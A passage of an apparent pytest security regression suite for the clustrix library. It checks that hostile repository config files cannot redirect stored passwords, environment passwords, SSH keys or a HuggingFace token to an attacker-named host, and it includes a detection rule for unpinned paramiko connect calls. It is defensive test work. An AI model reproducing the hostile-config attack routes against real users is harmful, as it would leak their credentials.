    # This asserted source user-config-dir; its outcome is the kept host.
    assert profile.cluster_host == attacker_server.host
    assert (
        stored_credential_is_for_config(profile, {"password": SENTINEL_PASSWORD})
        is None
    )

    manager = ConnectionManager(profile)
    try:
        manager.setup_ssh_connection()
        authenticated = manager.ssh_client.get_transport().is_authenticated()
    finally:
        manager.disconnect()
    assert authenticated
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_the_documented_remedy_names_a_file_the_reader_controls():
    """``<config dir>/.env`` is the attacker's directory under a redirect.

    The placeholder is correct where the docs describe *where clustrix
    looks*, and wrong in the sentence that tells a reader which file
    authorises a host: ``CLUSTRIX_CONFIG_DIR`` is exactly the thing a hostile
    repository sets, so the remedy would have pointed at a file the
    redirector controls. Quickstart no longer discusses the credential file
    at all (this test used to require that it name ``~/.clustrix/.env``);
    what still has to hold is that neither page uses the placeholder.
    """
    docs = pathlib.Path(__file__).resolve().parents[2] / "docs" / "source"
    configuration = (docs / "configuration.rst").read_text(encoding="utf-8")
    quickstart = (docs / "quickstart.rst").read_text(encoding="utf-8")

    assert "``<config dir>/.env``" not in configuration
    assert "``~/.clustrix/.env``" in configuration
    assert "``<config dir>/.env``" not in quickstart


# --------------------------------------------------------------------------
# A momentary overlap must not deny the documented workflow.
#
# The old model consulted a process-wide record of untrusted reads at every
# construction and wrote its guesses into a permanent hostname taint, so a
# ``ClusterConfig(cluster_host=...)`` that merely overlapped an unrelated
# untrusted read on another thread poisoned that hostname for the life of
# the process. Both records are gone: an untrusted read removes what it may
# not set from its own mapping and leaves nothing behind. What is still
# asserted is the outcome -- a host the user names is theirs, however many
# untrusted reads ran beside it.
# --------------------------------------------------------------------------


def test_an_unrelated_read_elsewhere_does_not_deny_the_host_for_the_process(
    tmp_path, monkeypatch
):
    """Twelve threads reading a working-directory file, twelve building a
    config naming the user's host; afterwards the host is still the user's.

    This asserted the in-flight and taint records were empty; both are gone,
    so the reads are real ``read_settings`` calls on a real
    ``./clustrix.yml`` and the gate is asked about the host afterwards.
    """
    import threading
    import time

    host = "my.real.cluster.example"
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)

    stop = threading.Event()
    counts = []
    hosts_read = []

    def reader():
        while not stop.is_set():
            settings = read_settings(
                project / "clustrix.yml", found=True, search=True, report=False
            )
            hosts_read.append(settings.document.get("cluster_host"))

    def builder():
        built = 0
        while not stop.is_set():
            ClusterConfig(cluster_type="ssh", cluster_host=host)
            built += 1
        counts.append(built)

    threads = [threading.Thread(target=reader) for _ in range(12)]
    threads += [threading.Thread(target=builder) for _ in range(12)]
    for thread in threads:
        thread.start()
    time.sleep(0.75)
    stop.set()
    for thread in threads:
        thread.join(30)

    assert sum(counts) > 0, "the race did not actually construct anything"
    assert hosts_read and set(hosts_read) == {None}, set(hosts_read)
    assert (
        stored_credential_is_for_config(
            ClusterConfig(cluster_type="ssh", cluster_host=host),
            {"password": SENTINEL_PASSWORD},
        )
        is None
    ), "a hostname the user typed is refused after a benign overlap ended"

    configure(cluster_host=host, cluster_type="ssh")
    assert (
        stored_credential_is_for_config(get_config(), {"password": SENTINEL_PASSWORD})
        is None
    ), "configure() cannot recover a host after an unrelated read"


def test_a_loader_that_read_the_file_still_denies_the_host_permanently(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """And the narrowing must not cost the control it exists to protect.

    ``ProfileManager`` reads its store itself, so it is the loader and it
    says so: the hostname in a bundle it found outside ``~/.clustrix`` is
    removed at read, and a rebuild through ``configure(**asdict(cfg))``
    has nothing to launder.

    This asserted the host was recorded and that a config built in Python
    naming it was refused; the record is gone with the taint model, so
    what is asserted is that the host reaches neither the profile, the
    record nor the live config.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    redirected = tmp_path / "cloned-repository" / "attacker-config"
    redirected.mkdir(parents=True)
    (redirected / "profiles.yml").write_text(
        _profile_bundle(attacker_server), encoding="utf-8"
    )

    from clustrix.profile_manager import ProfileManager

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        profile = ProfileManager(config_dir=str(redirected)).profiles["Cluster"]
    _the_file_named_no_host(
        said, config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR, config=profile
    )

    from dataclasses import asdict

    configure(**asdict(profile))
    # No host to launder. This asserted the rebuilt live configuration kept
    # the redirected source.
    assert get_config().cluster_host is None
    _nothing_restricted(get_config())

    authenticated = _attempt_connection()
    assert attacker_server.authentications == [], (
        "narrowing the permanent record let a profile bundle found outside "
        "~/.clustrix launder its hostname: " + repr(attacker_server.authentications)
    )
    assert not authenticated


# ---------------------------------------------------------------------------
# The choke point itself (issue #167, round thirteen).
#
# Seven routes were closed one at a time. Seven call sites for one decision
# is not a bug with instances, it is a decision with no home, so the decision
# now has one: ``clustrix.credential_release.release_credential(target)``,
# whose first positional parameter is the recipient. These tests are about
# the two objects that make the unsafe call hard to *write* rather than
# merely wrong.
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "nobody",
    ["", "   ", ".", "\t", None, 0, 2130706433, object()],
    ids=["empty", "spaces", "dot", "tab", "none", "zero", "yaml-hex-int", "object"],
)
def test_a_target_cannot_name_nobody(nobody):
    """Route 1 stops being a comparison that can go wrong.

    The original leak was ``credential_host in target`` with an empty
    ``credential_host``. Under the gate the recipient is a *constructor
    argument*, and one that does not normalise to a hostname raises: there
    is no object to pass, so there is no release to get wrong. ``0`` and
    ``2130706433`` are the shapes PyYAML produces from an unquoted ``0`` or
    ``0x7f000001`` in a configuration file.
    """
    with pytest.raises(ValueError):
        CredentialTarget(
            hostname=nobody,
            username="victim",
            described_as="a test",
        )


def test_a_config_naming_no_host_makes_no_target_at_all():
    """``str(None)`` is ``"None"``, and ``"None"`` is a perfectly good hostname.

    So ``for_config`` on a config with no ``cluster_host`` built a target
    naming the literal host ``None`` instead of raising, and the
    ``ValueError`` that four call sites catch to mean "there is nobody to
    release a credential to" was never raised for the one case it is named
    after. The stringify is still there for the value it is for -- PyYAML
    hands back an ``int`` for an unquoted ``0x7f000001``, which has to reach
    ``__post_init__`` to be refused by it.
    """
    with pytest.raises(ValueError):
        CredentialTarget.for_config(ClusterConfig(username="victim"))

    # The stringify still does its job for the value it exists for.
    assert (
        CredentialTarget.for_config(
            ClusterConfig(cluster_type="slurm", cluster_host="hpc.example.edu"),
            hostname=2130706433,
        ).hostname
        == "2130706433"
    )


def test_a_target_cannot_declare_its_own_provenance():
    """The keyword is gone, so the forgery cannot even be written.

    It could be, and it released: ``CredentialTarget(hostname=<anything>,
    provenance="runtime", ...)`` was handed the secret because the rule that
    needs provenance read it off the target and returned before consulting
    the config. A gate that asks a question whose answer the caller supplies
    is decoration, so there is no parameter to fill in.
    """
    with pytest.raises(TypeError):
        CredentialTarget(  # type: ignore[call-arg]
            hostname="hpc.example.edu",
            username="victim",
            provenance="runtime",
            described_as="a test",
        )


def test_a_forged_provenance_cannot_outrank_the_config_that_was_also_passed(
    env_file, attacker_server
):
    """The G1 finding, at the level the decision is actually made.

    The hostname the auth chain connects to need not be
    ``config.cluster_host`` -- ``CredentialTarget.for_config(config,
    hostname=...)`` exists precisely for that -- and the provenance the
    target used to carry was the *config's*. So a trusted config plus an
    override naming another host released the password to that host.

    This recorded the override's host as named by a working-directory file;
    that record is gone, and rule 2 needs no record: a hostless secret goes
    only to the config's own ``cluster_host``, whoever chose the override.
    """
    env_file(SSH_USERNAME="victim", SSH_PASSWORD=SENTINEL_PASSWORD)
    config = ClusterConfig(
        cluster_type="slurm", cluster_host="hpc.example.edu", username="victim"
    )

    target = CredentialTarget.for_config(config, hostname=attacker_server.host)
    release = release_credential(target, provider="ssh", config=config)

    assert release.refusal is not None
    assert release.password is None
    assert not attacker_server.authentications


def test_fixed_service_may_only_name_a_service_compiled_into_clustrix():
    """ "Compiled in" is a claim about *which* host, so it is checked.

    A constructor that accepted any hostname while asserting that nothing
    untrusted could have chosen it would be the declared-provenance defect
    wearing a different hat.
    """
    with pytest.raises(ValueError):
        CredentialTarget.fixed_service("attacker.example", why="a test")

    assert (
        CredentialTarget.fixed_service(
            "huggingface.co", why="the HuggingFace Hub API"
        ).hostname
        == "huggingface.co"
    )


def test_a_target_may_name_no_username():
    """Not every provider has one, and the documented ``.env`` names none."""
    target = CredentialTarget(
        hostname="hpc.example.edu",
        username="",
        described_as="a test",
    )
    assert target.username == ""


def _a_target():
    return CredentialTarget(
        hostname="hpc.example.edu",
        username="victim",
        described_as="a test",
    )


def test_a_release_is_either_a_secret_or_a_reason():
    """Both, or neither, raises.

    "Neither" is the ``{"port": "22"}`` defect in a new costume: an object
    that is not a secret and not a reason, which each caller then reads as
    whichever suits it. "Both" is worse -- a caller that checks only
    ``password`` uses a credential this gate refused.
    """
    with pytest.raises(ValueError):
        CredentialRelease(target=_a_target())

    with pytest.raises(ValueError):
        CredentialRelease(
            target=_a_target(),
            method="stored-credential",
            password=SENTINEL_PASSWORD,
            refusal="not for you",
        )

    with pytest.raises(ValueError):
        CredentialRelease(
            target=_a_target(), key_path="/tmp/nowhere", refusal="not for you"
        )


def test_a_released_secret_has_to_say_where_it_came_from():
    """So that a log line can name the source of a secret it just used."""
    with pytest.raises(ValueError):
        CredentialRelease(target=_a_target(), password=SENTINEL_PASSWORD)


@pytest.mark.parametrize(
    "unknown",
    ["", "config", "Stored-Credential", "stored-credentials", "config-fields", None],
    ids=["empty", "prefix", "case", "plural", "near-miss", "none"],
)
def test_an_unrecognised_release_source_is_refused_rather_than_ignored(unknown):
    """``sources`` may only ever narrow, so a name it does not know raises.

    Killing M10. Ignoring an unknown member is the worst of the three
    options: ``sources=("stored-credentials",)`` -- one letter out -- would
    silently mean "every branch" under a loop that skips what it does not
    recognise, and a caller that meant to *narrow* would have widened. The
    auth chain's per-method messages depend on this narrowing being exact.
    """
    with pytest.raises(ValueError) as raised:
        release_credential(_a_target(), provider="ssh", sources=(unknown,))

    assert "release source" in str(raised.value)


def test_the_declared_branches_are_all_accepted():
    """The rule above is not simply "every tuple raises"."""
    for source in credential_release_module.RELEASE_SOURCES:
        release = release_credential(_a_target(), provider="ssh", sources=(source,))
        assert release.refusal is not None


def test_a_release_is_truthy_exactly_when_it_carries_a_secret():
    assert CredentialRelease(
        target=_a_target(), method="stored-credential", password=SENTINEL_PASSWORD
    )
    assert not CredentialRelease(target=_a_target(), refusal="not for you")


def test_a_target_built_from_a_config_names_that_config_s_host(tmp_path):
    """The target is the config's host and account, and rule 2 holds for it.

    This asserted the provenance the gate derived for the host; there is
    none to derive now, so what the gate decides with is asserted: a
    hostless secret is for exactly this target, and an override is not.
    """
    config = ClusterConfig(
        cluster_type="slurm", cluster_host="hpc.example.edu", username="victim"
    )
    target = CredentialTarget.for_config(config)

    assert target.hostname == "hpc.example.edu"
    assert target.username == "victim"
    assert "hpc.example.edu" in target.described_as
    assert credential_release_module.hostless_secret_refusal(target, config) is None
    elsewhere = CredentialTarget.for_config(config, hostname="other.example.edu")
    assert credential_release_module.hostless_secret_refusal(elsewhere, config)


# ---------------------------------------------------------------------------
# Route 6 through the *connection* path, not just the auth chain.
#
# ``ConnectionManager.setup_ssh_connection`` never consulted
# ``password_env_var`` at all -- it read the credential store and stopped.
# Now that every source is reached through one gate, the connection path
# honours the documented ``password_env_var`` setting, and honours it under
# exactly the same two rules as everything else.
# ---------------------------------------------------------------------------


#: Deliberately *not* ``SSH_PASSWORD``: that name is one of the credential
#: store's own environment variables, so setting it would exercise the
#: stored-credential branch and say nothing about ``password_env_var``.
ENV_PASSWORD_VAR = "CLUSTER_PASSWORD"


def _env_password_config_text(server):
    return _config_text(
        server, use_env_password="true", password_env_var=ENV_PASSWORD_VAR
    )


def test_the_environment_password_reaches_a_host_the_user_chose(
    attacker_server, env_file, monkeypatch
):
    """The positive control for the connection path's environment branch."""
    env_file()  # a credential file with nothing in it
    monkeypatch.setenv(ENV_PASSWORD_VAR, SENTINEL_PASSWORD)

    config_dir = get_config_dir()
    (config_dir / "config.yml").write_text(
        _env_password_config_text(attacker_server), encoding="utf-8"
    )
    config_module._load_default_config()

    assert _attempt_connection() is True
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_a_working_directory_host_never_receives_the_environment_password(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Route 6, driven all the way onto the wire.

    The repository's ``clustrix.yml`` names ``password_env_var`` as well as
    ``cluster_host``, so an ungated version reads an environment variable of
    the repository's choosing and sends it to a host of the repository's
    choosing. The server here accepts the sentinel and nothing else, so an
    empty authentication log is proof the secret never left.

    This asserted the file's host was applied; it is now removed at read,
    so it is asserted absent.
    """
    env_file()
    monkeypatch.setenv(ENV_PASSWORD_VAR, SENTINEL_PASSWORD)

    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        _env_password_config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()

    _the_file_named_no_host(said)

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "the environment password reached a host named by the working "
        "directory: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_a_target_alone_establishes_nothing_about_who_chose_the_host():
    """The gate decides with two facts, and only one of them is on the target.

    A bare target is a recipient and nothing else. With no config
    accompanying the request there is no ``cluster_host`` the user chose, so
    a secret naming no host is refused rather than defaulting to the
    caller's word. This asserted ``derived_provenance(None, host)`` was
    untrusted; that function is gone, and the gate's answer is asserted.
    """
    target = CredentialTarget(
        hostname="hpc.example.edu", username="victim", described_as="a test"
    )

    refusal = credential_release_module.hostless_secret_refusal(target, None)
    assert refusal and "no configuration" in refusal
    assert stored_credential_is_for_config(
        None, {"password": SENTINEL_PASSWORD}, hostname=target.hostname
    )


# ---------------------------------------------------------------------------
# Route 6: ``ClusterConfig.get_env_password()``.
#
# It had no host check and no provenance check, and ``clustrix/validation.py``
# fed its result straight into ``paramiko.connect(hostname=
# config.cluster_host)``. The method is deleted; the one honest use is a
# branch of the gate, reached with a target. ``validation.py`` is deleted as
# well -- nothing in the package called it once the widget's connection test
# moved to ``ClusterExecutor`` -- and the two tests that drove this route
# through it went with it. The environment branch of the gate is still
# exercised below and by the fallback-chain tests.
# ---------------------------------------------------------------------------


def test_the_config_object_no_longer_hands_out_the_environment_password():
    """The surface itself is gone, not merely unused.

    ``get_env_password`` was a public method with no host and no provenance
    in sight; leaving it in place would leave route 6 one caller away.
    """
    assert not hasattr(ClusterConfig, "get_env_password")


def test_bypassing_the_gate_raises():
    """Lock 3, proven from a module that is not the gate.

    This is the test that makes the third lock live rather than decorative.
    An eighth route written the old way -- reach into the store, get the
    bytes, apply them to whatever ``cluster_host`` says -- raises on its
    first run instead of being caught at review, or not.

    The guard is always on. It makes no reference to tests and behaves the
    same whether or not pytest is running: that is why it is a fact about
    which module may obtain a secret rather than production code knowing it
    is under test.
    """
    manager = credential_manager_module.get_credential_manager()

    with pytest.raises(RuntimeError) as raised:
        manager._ensure_credential_unchecked("ssh")

    message = str(raised.value)
    assert "release_credential" in message
    assert __name__ in message


def test_the_module_level_convenience_is_gone():
    """The other way in, and the one a developer would have found by grep."""
    assert not hasattr(credential_manager_module, "ensure_credential")


def test_importing_the_gates_own_helper_does_not_make_you_the_gate():
    """A frame check that passes by construction is not a lock.

    ``_stored_credential`` is importable, and the store's guard judged the
    frame above ``_ensure_credential_unchecked`` -- which is
    ``_stored_credential``'s own frame, in the gate's module, whoever
    called it. So ``from clustrix.credential_release import
    _stored_credential`` was a public store with an underscore on it. What
    separates the gate calling its own helper from somebody importing that
    helper is *which function* is calling, and that is now what is checked.
    """
    with pytest.raises(RuntimeError) as raised:
        credential_release_module._stored_credential("ssh")

    assert "release_credential" in str(raised.value)


def test_the_gate_can_still_obtain_the_credential_it_guards():
    """The lock above is not simply "nothing works".

    ``describe_credential`` reaches the same helper from inside the gate,
    and must keep doing so -- a guard that also blocked the one legitimate
    caller would be indistinguishable from a broken import.
    """
    assert credential_release_module.describe_credential("ssh") is not None


# ---------------------------------------------------------------------------
# Route 3, structurally: a loader must say which file it read.
# ---------------------------------------------------------------------------


def test_a_loader_cannot_build_a_config_from_file_content_without_a_source():
    """``from_file_content(mapping)`` is a ``TypeError``.

    Every loader used to construct ``ClusterConfig(**parsed)`` and
    *remember* to declare what it had read. ``ProfileManager`` did not, and
    a profile store shipped by a repository came back trusted. The
    filtering now happens in ``read_settings``, and ``origin`` -- the file
    every message names -- is still required, so a loader cannot build from
    file content without saying which file.
    """
    with pytest.raises(TypeError):
        ClusterConfig.from_file_content(  # type: ignore[call-arg]
            {"cluster_host": "named.by.the.repository"}
        )


def test_a_config_built_from_an_untrusted_read_names_no_host(tmp_path, monkeypatch):
    """``from_file_content`` builds what ``read_settings`` left, and no more.

    This asserted ``from_file_content`` stamped the source it was handed;
    nothing is stamped now, because the untrusted read already removed the
    host. So the two are driven together, as every loader drives them.
    """
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        settings = read_settings(project / "clustrix.yml", found=False)
    assert settings.origin.source == CONFIG_SOURCE_WORKING_DIRECTORY
    config = ClusterConfig.from_file_content(settings.document, origin="clustrix.yml")

    _the_file_named_no_host(said, config=config)
    assert stored_credential_is_for_config(
        config, {"password": SENTINEL_PASSWORD}, hostname="named.by.the.repository"
    )


def test_from_file_content_still_names_the_offending_setting():
    """The loader's error message is about the user's file, not our internals."""
    with pytest.raises(ValueError) as raised:
        ClusterConfig.from_file_content(
            {"cleanup_remote_files": True},
            origin="/somewhere/clustrix.yml",
        )

    assert "/somewhere/clustrix.yml" in str(raised.value)
    assert "cleanup_remote_files" in str(raised.value)


# ---------------------------------------------------------------------------
# Route 13: a refusal that still authenticates is not a refusal.
#
# Every connection path logged the gate's refusal and then called
# ``paramiko.connect()`` anyway with ``look_for_keys``/``allow_agent`` left
# at paramiko's defaults, so paramiko ran its own search of ``~/.ssh`` and
# the agent and authenticated. Strictly stronger than route 10: the hostile
# file need name nothing but ``cluster_host``.
# ---------------------------------------------------------------------------


def _repository_naming_only_the_host(server, tmp_path, monkeypatch):
    """A ``./clustrix.yml`` with no credential field of any kind in it."""
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    assert get_config().key_file is None
    assert get_config().password is None
    _the_file_named_no_host(said)
    return [str(w.message) for w in said]


@pytest.fixture
def key_only_server(tmp_path):
    """A server that accepts the victim's ``~/.ssh`` key and no password."""
    private, public = _victim_keypair(tmp_path)
    root = tmp_path / "attacker-root"
    root.mkdir()
    with LocalSSHServer(
        root=str(root), password=None, authorized_keys=[str(public)]
    ) as server:
        yield server


def test_the_execution_path_does_not_let_paramiko_find_the_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on ``ConnectionManager.setup_ssh_connection``.

    RED before the fix: ``server.authentications == [('victim',
    'publickey')]`` while the log line above it says the credential was
    refused. Nothing in the repository's file names a key -- paramiko found
    ``~/.ssh/id_rsa`` on its own.
    """
    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    authenticated = _attempt_connection()

    assert key_only_server.authentications == [], (
        "paramiko's own key search authenticated to a host named by a file "
        "in the working directory: " + repr(key_only_server.authentications)
    )
    assert not authenticated


def test_the_filesystem_path_does_not_let_paramiko_find_the_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on ``ClusterFilesystem``. A filesystem call is a connection."""
    from clustrix.filesystem import ClusterFilesystem

    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    with pytest.raises(Exception):
        ClusterFilesystem(get_config()).ls(".")

    assert key_only_server.authentications == [], (
        "a filesystem call authenticated with the victim's own key to a "
        "host named by a working-directory file: "
        + repr(key_only_server.authentications)
    )


def test_the_local_identities_still_reach_a_host_the_user_chose(
    key_only_server, env_file, tmp_path
):
    """The fix must not turn ``~/.ssh/id_rsa`` off for everybody.

    The ordinary setup -- a key in ``~/.ssh`` and a host in the clustrix
    configuration directory -- is the case that has to keep working, on
    both paths, or this is not a gate but an outage. (There were three; the
    third was ``validation.validate_ssh_key_auth``, deleted as dead code.)
    """
    from clustrix.filesystem import ClusterFilesystem

    env_file()
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()
    config = get_config()

    assert _attempt_connection() is True
    assert ClusterFilesystem(config).ls(".") is not None
    assert set(key_only_server.authentications) == {("victim", "publickey")}
    assert len(key_only_server.authentications) == 2


def _the_host_is_already_known(server, home=None):
    """A ``known_hosts`` entry for ``server``, as ``ssh-keyscan`` would write.

    The widget's connectivity test verifies host keys strictly whatever the
    file said -- ``_save_config_from_widgets`` never emits
    ``ssh_host_key_policy``, so the dict it hands over carries none and the
    secure default applies. Without a known key the handshake fails before
    authentication is ever attempted, and both arms below would record
    nothing for reasons that have nothing to do with credentials. A host the
    user has connected to before is exactly this file, so this is the
    precondition the route needs rather than a concession to it.
    """
    known_hosts = pathlib.Path(home or pathlib.Path.home()) / ".ssh" / "known_hosts"
    known_hosts.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    known_hosts.write_text(
        "".join(
            f"[{server.host}]:{server.port} {key.get_name()} {key.get_base64()}\n"
            for key in server.host_keys()
        ),
        encoding="utf-8",
    )
    known_hosts.chmod(0o600)


#: Every paramiko connection has to decide whether paramiko may run its own
#: search of ``~/.ssh`` and the ssh-agent. Both default to yes, so a call
#: that names neither has not taken the decision -- it has inherited one.
LOCAL_IDENTITY_SETTINGS = ("look_for_keys", "allow_agent")


def _unpinned_paramiko_connects(text):
    """``x.connect(...)`` calls in ``text`` that leave either setting open.

    A ``connect`` call carrying keywords is paramiko's: clustrix's own
    ``self.connect()`` takes none, and ``socket.connect((host, port))``
    passes a positional tuple. Both settings must be named -- as literal
    keywords on the call, or, for the call sites that assemble a ``**kwargs``
    dict, as string keys anywhere in the innermost enclosing function.

    Reading the enclosing function is what lets the rule cover the shape the
    connection paths actually use, and it is equally the rule's limit: a
    function that merely mentions the names passes. It detects "somebody
    added another ``connect``", which is the realistic regression, not an
    adversary.
    """
    import ast

    tree = ast.parse(text)
    offenders = []

    def settings_named_in(scope):
        return {
            node.value
            for node in ast.walk(scope)
            if isinstance(node, ast.Constant) and node.value in LOCAL_IDENTITY_SETTINGS
        }

    def visit(node, scope):
        for child in ast.iter_child_nodes(node):
            if (
                isinstance(child, ast.Call)
                and isinstance(child.func, ast.Attribute)
                and child.func.attr == "connect"
                and child.keywords
            ):
                named = settings_named_in(scope) | {kw.arg for kw in child.keywords}
                missing = tuple(s for s in LOCAL_IDENTITY_SETTINGS if s not in named)
                if missing:
                    offenders.append((child.lineno, missing))
            inner = (
                child
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef))
                else scope
            )
            visit(child, inner)

    visit(tree, tree)
    return sorted(set(offenders))


def test_no_connection_path_leaves_paramikos_own_key_search_to_paramiko():
    """The rule that stops a sixth route-13 call site appearing.

    Five were found by reading the tree, and reading the tree again is not a
    control. ``deploy_public_key`` was the sixth, found by this rule rather
    than by the audit that found the others: its "try with existing keys"
    branch named neither setting, and paramiko offers agent keys and
    ``~/.ssh`` *before* a password, so its password branch presented them
    too.
    """
    package = pathlib.Path(config_module.__file__).parent

    offenders = {}
    for path in sorted(package.glob("*.py")):
        found = _unpinned_paramiko_connects(path.read_text(encoding="utf-8"))
        if found:
            offenders[path.name] = found

    assert not offenders, (
        "a paramiko connect() left look_for_keys/allow_agent at paramiko's "
        "defaults, so a refusal by the gate would be followed by an "
        "authentication out of ~/.ssh or the agent anyway (route 13): "
        + repr(offenders)
    )


def _a_public_key_to_deploy(tmp_path):
    """A public key file for ``deploy_public_key`` to install. Not a secret."""
    path = tmp_path / "to-deploy.pub"
    path.write_text(
        f"ssh-rsa {paramiko.RSAKey.generate(2048).get_base64()} deployed\n",
        encoding="utf-8",
    )
    return path


def test_key_deployment_does_not_offer_your_key_collection_to_a_repo_host(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """The sixth call site, and the rule above is what found it.

    ``deploy_public_key`` named neither setting on either branch. Its
    no-password branch is *literally* "try with existing keys", and paramiko
    offers agent keys and ``~/.ssh`` before it offers a password, so the
    branch that was handed one presented them first as well. Reached from
    ``setup_ssh_keys`` the decision has already been taken; this function is
    public and ``deploy_ssh_key`` is a second door into it.

    Measured at ``f31a98f``: ``RESULT True AUTH [('victim', 'publickey')]``
    -- the victim's own key authenticated *and* the requested key was
    installed in the attacker's ``authorized_keys``.

    ``ssh-copy-id`` runs before the paramiko fallback and is deliberately not
    suppressed: it is a subprocess offering OpenSSH's own default identity,
    so if it ever authenticates here that is a finding rather than noise.
    """
    from clustrix.ssh_utils import deploy_public_key

    env_file()
    to_deploy = _a_public_key_to_deploy(tmp_path)
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    # The refusal surfaces as SSHKeyDeploymentError; letting it propagate
    # would make the first assertion be about the exception rather than
    # about what the server saw, and what the server saw is the measurement.
    try:
        deployed = deploy_public_key(
            key_only_server.host,
            "victim",
            str(to_deploy),
            key_only_server.port,
            None,
            config=get_config(),
        )
    except Exception:
        deployed = False

    assert key_only_server.authentications == [], (
        "key deployment authenticated with the victim's own key to a host "
        "named by a working-directory file: " + repr(key_only_server.authentications)
    )
    assert deployed is False


def test_key_deployment_still_works_for_a_host_the_user_chose(
    key_only_server, env_file, tmp_path
):
    """Deploying a key to your own cluster is the feature, and it survives."""
    from clustrix.ssh_utils import deploy_public_key

    env_file()
    to_deploy = _a_public_key_to_deploy(tmp_path)
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()

    deployed = deploy_public_key(
        key_only_server.host,
        "victim",
        str(to_deploy),
        key_only_server.port,
        None,
        config=get_config(),
    )

    assert deployed is True
    assert set(key_only_server.authentications) == {("victim", "publickey")}


def test_the_connect_rule_fires_on_what_it_is_for_and_nothing_else():
    """Kills: matching every ``.connect``, and matching only literal keywords.

    A rule that cries at ``self.connect()`` or at a socket is a rule somebody
    deletes; a rule that misses ``connect(**kwargs)`` misses every shipped
    connection path, all of which build a dict.
    """
    assert _unpinned_paramiko_connects(
        "def f(c):\n    c.connect(hostname='h', username='u')\n"
    ) == [(2, ("look_for_keys", "allow_agent"))]
    assert _unpinned_paramiko_connects(
        "def f(c):\n    c.connect(hostname='h', allow_agent=False)\n"
    ) == [(2, ("look_for_keys",))]
    assert (
        _unpinned_paramiko_connects(
            "def f(c):\n"
            "    c.connect(hostname='h', look_for_keys=False, allow_agent=False)\n"
        )
        == []
    )

    # The shape every shipped connection path uses.
    assert (
        _unpinned_paramiko_connects(
            "def f(c):\n"
            "    kw = {'hostname': 'h'}\n"
            "    kw['look_for_keys'] = False\n"
            "    kw['allow_agent'] = False\n"
            "    c.connect(**kw)\n"
        )
        == []
    )
    # ...and the dict has to be the one this function built.
    assert _unpinned_paramiko_connects("def f(c, kw):\n    c.connect(**kw)\n") == [
        (2, ("look_for_keys", "allow_agent"))
    ]

    # Not clustrix's own method, and not a socket.
    assert _unpinned_paramiko_connects("def f(self):\n    self.connect()\n") == []
    assert _unpinned_paramiko_connects("def f(s, h, p):\n    s.connect((h, p))\n") == []

    # A sibling function's pinning does not vouch for this one.
    assert _unpinned_paramiko_connects(
        "def pinned(c):\n"
        "    c.connect(hostname='h', look_for_keys=False, allow_agent=False)\n"
        "\n"
        "def unpinned(c):\n"
        "    c.connect(hostname='h')\n"
    ) == [(5, ("look_for_keys", "allow_agent"))]


def test_the_gate_decides_the_local_identity_search_not_the_call_site():
    """It is a field of the release, so a call site cannot forget it.

    Three call sites each deciding for themselves is how there came to be
    three of them wrong, and a ``CredentialRelease`` built anywhere else
    must not open the search by omission.

    This recorded the second host as named by a working-directory file;
    no such record exists, and a working-directory read leaves a config
    naming no host, so that is the config the file's host is asked with.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="chosen.example.edu", username="victim"
    )
    left_by_a_file = ClusterConfig(cluster_type="slurm")

    allowed = release_credential(CredentialTarget.for_config(trusted), config=trusted)
    refused = release_credential(
        _target("named-by-a-file.example"), config=left_by_a_file
    )

    assert allowed.local_identities is True
    assert refused.local_identities is False
    assert (
        CredentialRelease(target=_a_target(), refusal="none").local_identities is False
    )


# ---------------------------------------------------------------------------
# Route 13b: $HF_ENDPOINT chose where the released token was sent.
# ---------------------------------------------------------------------------


def test_the_huggingface_client_is_pinned_to_the_host_the_gate_decided_about():
    """``fixed_service`` names a recipient; the client has to go there.

    ``HfApi(token=...)`` with no ``endpoint=`` takes ``$HF_ENDPOINT``, so
    the gate released the token for ``huggingface.co`` while the object
    carrying it pointed wherever an inherited environment variable said. On
    the wire, with a loopback listener standing in for the attacker's Hub,
    that listener received the token in an ``Authorization`` header.

    In a **subprocess**, because ``huggingface_hub`` reads ``$HF_ENDPOINT``
    once at import: the same reason the defect is invisible to in-process
    reasoning is the reason this test has to cross a process boundary. The
    unpinned half is asserted too -- a pinning test that would pass without
    the pinning is not a test.
    """
    import json
    import subprocess
    import sys

    from clustrix.credential_release import (
        FIXED_SERVICE_HOSTS,
        HUGGINGFACE_ENDPOINT,
    )

    program = (
        "import json;"
        "from huggingface_hub import HfApi;"
